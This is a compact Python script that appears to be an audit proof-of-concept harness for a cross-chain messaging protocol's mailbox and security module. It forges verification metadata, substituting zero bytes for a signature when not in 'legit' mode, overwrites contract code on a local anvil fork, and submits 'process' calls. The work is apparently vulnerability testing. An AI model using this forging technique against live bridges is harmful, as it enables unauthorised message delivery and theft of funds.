from pqr import *
import hyr,yaml,subprocess
def nd(m,p):
    p=[('latest' if x==hyr.B else x) if not isinstance(x,(dict,list)) else x for x in p]; return f.rpc(m,p)
hyr.node=nd; Bx=hyr.Bx; w32=hyr.w32
def lam(ms):
    m=int.from_bytes(keccak(ms),'big'); return b''.join(sec(0,i,m>>i&1) for i in range(256))+b''.join(keccak(sec(0,i,1-(m>>i&1))) for i in range(256))
PQA=None
_leaf=hyr.leafmeta
def leaf(m,ms,sign,OV,LV,short):
    if PQA and m.lower()==PQA.lower(): LV.append((m,'pq',6)); return lam(ms) if LEGIT else bytes(16384)
    return _leaf(m,ms,sign,OV,LV,short)
hyr.leafmeta=leaf; LEGIT=False
def mbx(route):
    r=hyr.ec(route,'mailbox()'); return '0x'+r[-40:] if isinstance(r,str) and len(r)==66 else hyr.MB
def rootof(route,mb):
    r=hyr.ec(route,'interchainSecurityModule()'); return ('0x'+r[-40:],1) if isinstance(r,str) and len(r)==66 and int(r,16) else ('0x'+hyr.ec(mb,'defaultIsm()')[-40:],0)
def build(route,o,s,body,want,legit=False,nonce=77,mb=None):
    global LEGIT; LEGIT=legit; hyr.VAL={}; hyr.C_.clear(); mb=mb or mbx(route)
    ld=int(hyr.ec(mb,'localDomain()'),16); ms=b'\3'+nonce.to_bytes(4,'big')+o.to_bytes(4,'big')+s+ld.to_bytes(4,'big')+w32(route)+body
    OV,LV={},[]; meta=hyr.tree(rootof(route,mb)[0],ms,want,True,OV,LV,set()); return mb,meta,ms,OV,LV
def plant(OV):
    for a,c in OV.items(): f.rpc('anvil_setCode',[a,c['code']])
def proc(mb,meta,ms): r=f.tx(ANY,mb,cd('process(bytes,bytes)',(meta,ms)),gas=20000000); return why(r)
def yam(i): return yaml.safe_load(subprocess.run(['git','-C','/home/user/workspace/repo','show','origin/main:findings/'+i+'.md'],capture_output=True,text=True).stdout.split('\n---\n')[0].strip('-\n'))
